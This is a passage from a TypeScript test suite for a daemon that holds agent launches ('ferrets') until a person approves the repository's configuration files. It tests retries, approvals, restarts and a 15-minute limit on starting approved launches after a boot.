    expect(w.w.resumed).toHaveLength(3);
    expect(Object.keys(w.w.state.waiting).sort()).toEqual(['ferret-1', 'ferret-2']);
  });

  test('an approval while the daemon stops starts nobody, and the rows stay', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await w.files.read(subject());
    w.w.stopping = true;
    expect((await w.files.approve(subject(), read.digest as string)).resumed).toBe(0);
    expect(w.w.resumed).toEqual([]);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
  });

  test('rows armed right after the loop ended get a loop of their own', async () => {
    const { w, files, digest } = await approvedButNotStarted({ ask: 'ask_1' });
    await w.advance(600_000);
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 gave-up');
    expect(w.sleeping()).toBe(0);
    // The person presses again: refused again, and a new loop waits.
    expect((await files.approve(subject(), digest)).resumed).toBe(0);
    expect(w.sleeping()).toBe(1);
    w.resumeOk = () => true;
    await w.advance(2_000);
    expect(w.state.waiting).toEqual({});
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 started');
  });

  test('started by hand meanwhile: it is not started again, and its row goes', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm2' };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.state.waiting).toEqual({});
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 running');
  });

  test('started by hand and ended again meanwhile (its last end is no longer the refused start): not started again, row goes', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: false, mark: 'm2' };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.state.waiting).toEqual({});
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 moved-on');
  });

  test('anything written to the ferret since the last refused try (a launch by hand that failed): not started again', async () => {
    const { w } = await approvedButNotStarted();
    w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: true, mark: 'm2' };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 moved-on');
  });

  test('the daemon died after the start and before the row went: the ferret worked and ended, so a boot does not start it again', async () => {
    const before = await approvedButNotStarted();
    const after = world();
    after.w.state = before.w.state;
    after.w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: false, mark: 'm9' };
    await after.files.boot();
    await after.w.advance(60_000);
    expect(after.w.resumed).toEqual([]);
    expect(after.w.state.waiting).toEqual({});
    expect(after.w.logged.at(-1)).toBe('repo files: ferret-1 moved-on');
  });

  test('a refusal that wrote something (it got as far as a pane) is never tried again by itself', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.resumeOk = () => false;
    const { read } = await w.files.read(subject());
    // The refused start moved the ferret's state time on: something was written.
    w.deps.ferrets.resume = async id => {
      w.w.resumed.push(id);
      w.w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: true, mark: 'm2' };
      return 'refused';
    };
    await w.files.approve(subject(), read.digest as string);
    await w.w.advance(300_000);
    expect(w.w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
    expect(w.w.sleeping()).toBe(0);
    expect(w.w.logged).toEqual(['repo files: ferret-1 needs-you']);
  });

  test('any other answer than "refused" (the start failed) or a throw is never tried again by itself, and its words are never logged', async () => {
    for (const answer of ['failed', 'throw'] as const) {
      const w = world();
      await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
      const { read } = await w.files.read(subject());
      w.deps.ferrets.resume = async id => {
        w.w.resumed.push(id);
        if (answer === 'throw') throw new Error('no runtime x exists at /home/owner');
        return 'failed';
      };
      await w.files.approve(subject(), read.digest as string);
      await w.w.advance(300_000);
      expect(w.w.resumed).toEqual(['ferret-1']);
      expect(w.w.logged).toEqual(['repo files: ferret-1 needs-you']);
      expect(w.w.logged.join('')).not.toContain('/home/owner');
    }
  });

  test('after 3 minutes it stops trying: the row still waits, the ask stays open, and the log says so once', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    await w.advance(179_999);
    // The first try, then at 2, 7, 17, 37, 67, 97, 127 and 157 seconds.
    expect(w.resumed).toHaveLength(9);
    await w.advance(1);
    expect(w.resumed).toHaveLength(10);
    await w.advance(600_000);
    expect(w.resumed).toHaveLength(10);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.closed).toEqual([]);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 gave-up']);
    expect(w.sleeping()).toBe(0);
  });

  test('two approvals of the same digest at once: each waiting ferret starts once, and one loop serves both', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(w.files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.resumeOk = () => false;
    const { read } = await w.files.read(subject());
    const both = await Promise.all([
      w.files.approve(subject(), read.digest as string),
      w.files.approve(subject(), read.digest as string),
    ]);
    expect(both.map(done => done.resumed)).toEqual([0, 0]);
    expect(w.w.resumed.sort()).toEqual(['ferret-1', 'ferret-2']);
    expect(w.w.sleeping()).toBe(1);
    w.w.resumeOk = () => true;
    await w.w.advance(2_000);
    expect(w.w.resumed.sort()).toEqual(['ferret-1', 'ferret-1', 'ferret-2', 'ferret-2']);
    expect(w.w.state.waiting).toEqual({});
    await w.w.advance(60_000);
    expect(w.w.resumed).toHaveLength(4);
  });

  test('a person pressing Approve again while the loop waits starts it at once, and the loop then has nothing to try', async () => {
    const { w, files, digest } = await approvedButNotStarted({ ask: 'ask_1' });
    w.resumeOk = () => true;
    expect((await files.approve(subject(), digest)).resumed).toBe(1);
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1', 'ferret-1']);
    expect(w.sleeping()).toBe(0);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 started']);
    expect(w.closed).toEqual([['ask_1', OWED]]);
  });

  test('a try that breaks (the state cannot be read) ends that ferret’s tries, said once, and the row stays', async () => {
    const { w, deps } = await approvedButNotStarted();
    let broken = false;
    const read = deps.state.read;
    deps.state.read = async () => (broken ? Promise.reject(new Error('disk')) : await read());
    broken = true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 needs-you']);
    broken = false;
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
  });

  test('an approved row whose ferret then starts some other way is withdrawn by its change, with its ask', async () => {
    const { w, files } = await approvedButNotStarted({ ask: 'ask_1' });
    w.resumeAnswer = () => 'failed';
    await w.advance(2_000);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm2' };
    await files.changed('ferret-1', 'started', false);
    expect(w.state.waiting).toEqual({});
    expect(w.closed).toEqual([['ask_1', 'The ferret started without this approval, so nothing waits for it.']]);
    // The approval stands: the owner's yes to these files is what the ask was for.
    expect(w.closedReasons).toEqual([['ask_1', 'approved']]);
  });

  test('one ferret approved, refused, then stopped by hand: its ask closes as approved (the yes worked)', async () => {
    const { w, files } = await approvedButNotStarted({ ask: 'ask_1' });
    w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm2' };
    await files.changed('ferret-1', 'stopped', false);
    expect(w.state.waiting).toEqual({});
    expect(w.closedReasons).toEqual([['ask_1', 'approved']]);
  });

  test('two ferrets wait on ONE ask: the first starts on the yes, the second is then stopped by hand: the ask closes as approved', async () => {
    const w = world();
    w.w.askId = () => 'ask_shared';
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(w.files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.resumeAnswer = id => (id === 'ferret-1' ? 'started' : 'refused');
    const { read } = await w.files.read(subject());
    expect((await w.files.approve(subject(), read.digest as string)).resumed).toBe(1);
    // The ask stays open while the second still waits.
    expect(w.w.closedReasons).toEqual([]);
    w.w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm2' };
    await w.files.changed('ferret-2', 'stopped', false);
    expect(w.w.state.waiting).toEqual({});
    expect(w.w.closedReasons).toEqual([['ask_shared', 'approved']]);
  });

  test('a ferret stopped by hand with NO approval ever given, or after the approval was revoked: the ask is withdrawn', async () => {
    const never = world();
    await expect(never.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    never.w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm2' };
    await never.files.changed('ferret-1', 'stopped', false);
    expect(never.w.closedReasons).toEqual([['ask-of-ferret-1', 'withdrawn']]);

    const { w, files } = await approvedButNotStarted({ ask: 'ask_1' });
    w.state = { ...w.state, files: {} };
    w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm2' };
    await files.changed('ferret-1', 'stopped', false);
    expect(w.closedReasons).toEqual([['ask_1', 'withdrawn']]);
  });

  test('a daemon that stops while the loop pauses ends the loop at once, without the time passing', async () => {
    const { w } = await approvedButNotStarted();
    w.resumeOk = () => true;
    w.stopNow();
    await w.advance(0);
    expect(w.sleeping()).toBe(0);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying']);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
  });

  test('two ferrets waiting on ONE approval: both refused, then both started by the loop, once each', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(w.files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.askId = () => 'ask_shared';
    w.w.resumeOk = () => false;
    const { read } = await w.files.read(subject());
    expect((await w.files.approve(subject(), read.digest as string)).resumed).toBe(0);
    expect(w.w.resumed.sort()).toEqual(['ferret-1', 'ferret-2']);
    w.w.resumeOk = () => true;
    await w.w.advance(2_000);
    await w.w.advance(600_000);
    expect(w.w.resumed.sort()).toEqual(['ferret-1', 'ferret-1', 'ferret-2', 'ferret-2']);
    expect(w.w.state.waiting).toEqual({});
    expect(w.w.logged.filter(line => line.endsWith('started')).sort()).toEqual([
      'repo files: ferret-1 started',
      'repo files: ferret-2 started',
    ]);
  });

  test('a refused try, a start by hand (its change withdraws the row), then a refusal for NEW files: the approval starts it, once', async () => {
    const { w, files } = await approvedButNotStarted({ ask: 'ask_1' });
    // The person presses Resume by hand: it runs, and its change withdraws the row.
    w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm2' };
    await files.changed('ferret-1', 'state', false);
    expect(w.state.waiting).toEqual({});
    // Later in the same daemon run it is refused for other files, and the person approves those.
    w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: true, mark: 'm3' };
    w.files['.claude/settings.json'] = { hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo other' }] }] } };
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    w.resumeOk = () => true;
    const { read } = await files.read(subject());
    expect((await files.approve(subject(), read.digest as string)).resumed).toBe(1);
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 started');
  });

  test('a write that fails for one claimed row ends only that row’s try: the others still start, and a second press starts the first', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(w.files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await w.files.read(subject());
    const update = w.deps.state.update;
    let failNext = false;
    let failed = false;
    w.deps.state.update = async change => {
      if (failNext) {
        failNext = false;
        throw new Error('disk');
      }
      return await update(change);
    };
    w.deps.ferrets.resume = async id => {
      w.w.resumed.push(id);
      // The start worked; the write that removes its row fails.
      failNext = id === 'ferret-1' && !failed;
      failed ||= failNext;
      return 'started';
    };
    const first = await w.files.approve(subject(), read.digest as string);
    expect(first.resumed).toBe(1);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
    expect(w.w.logged).toEqual(['repo files: ferret-1 needs-you', 'repo files: ferret-2 started']);
    // Neither row stayed in flight: the button finds the first one again.
    const second = await w.files.approve(subject(), read.digest as string);
    expect(second.resumed).toBe(1);
    expect(w.w.state.waiting).toEqual({});
  });

  test('the daemon stopping ends the loop: nothing more is tried, and the row waits', async () => {
    const { w } = await approvedButNotStarted();
    w.stopping = true;
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.sleeping()).toBe(0);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
  });

  test('the daemon dying between the claim and the start does not lose the row', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await w.files.read(subject());
    const hung = new RepoFiles({
      ...w.deps,
      ferrets: { ...w.deps.ferrets, resume: () => new Promise<'started'>(() => {}) },
    });
    void hung.approve(subject(), read.digest as string);
    await w.w.advance(0);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
  });

  test('a boot finds a row approved a moment ago and never started, and starts it', async () => {
    const before = await approvedButNotStarted({ ask: 'ask_1' });
    // The daemon restarted: the same stored rows and files, a new service, no loop running.
    const after = world();
    after.w.state = before.w.state;
    await after.files.boot();
    await after.w.advance(2_000);
    expect(after.w.resumed).toEqual(['ferret-1']);
    expect(after.w.state.waiting).toEqual({});
    expect(after.w.closed).toEqual([['ask_1', OWED]]);
    expect(after.w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 started']);
  });

  test('a boot leaves a row approved more than 15 minutes ago for the button: nothing wakes by itself days later', async () => {
    const before = await approvedButNotStarted({ ask: 'ask_1' });
    const after = world();
    const [key, approvals] = Object.entries(before.w.state.files)[0]!;
    after.w.state = {
      ...before.w.state,
      // The world's clock reads 2026-12-18T00:00:00Z.
      files: { [key]: approvals.map(held => ({ ...held, at: '2026-12-17T23:44:59.000Z' })) },
    };
    await after.files.boot();
    await after.w.advance(600_000);
    expect(after.w.resumed).toEqual([]);
    expect(Object.keys(after.w.state.waiting)).toEqual(['ferret-1']);
    expect(after.w.closed).toEqual([]);
    expect(after.w.logged).toEqual(['repo files: ferret-1 too-old']);
    // Just inside the 15 minutes it does start.
    const inside = world();
    inside.w.state = {
      ...before.w.state,
      files: { [key]: approvals.map(held => ({ ...held, at: '2026-12-17T23:45:00.000Z' })) },
    };
    await inside.files.boot();
    await inside.w.advance(2_000);
    expect(inside.w.resumed).toEqual(['ferret-1']);
  });

  test('a boot leaves a row whose approval is dated in the future (the clock went back) or unreadable: only 0 to 15 minutes starts', async () => {
    const before = await approvedButNotStarted({ ask: 'ask_1' });
    const [key, approvals] = Object.entries(before.w.state.files)[0]!;
    for (const at of ['2026-12-18T00:00:01.000Z', 'not a date']) {
      const after = world();
      after.w.state = {
        ...before.w.state,
        files: { [key]: approvals.map(held => ({ ...held, at })) },
      };
      await after.files.boot();
      await after.w.advance(600_000);
      expect(after.w.resumed).toEqual([]);
      expect(Object.keys(after.w.state.waiting)).toEqual(['ferret-1']);
      expect(after.w.logged).toEqual(['repo files: ferret-1 too-old']);
    }
  });

  test('a boot leaves a row that was never approved alone, and starts no loop for it', async () => {
    const { files, w } = world();
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await files.boot();
    await w.advance(60_000);
    expect(w.resumed).toEqual([]);
    expect(w.sleeping()).toBe(0);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.logged).toEqual([]);
  });
});
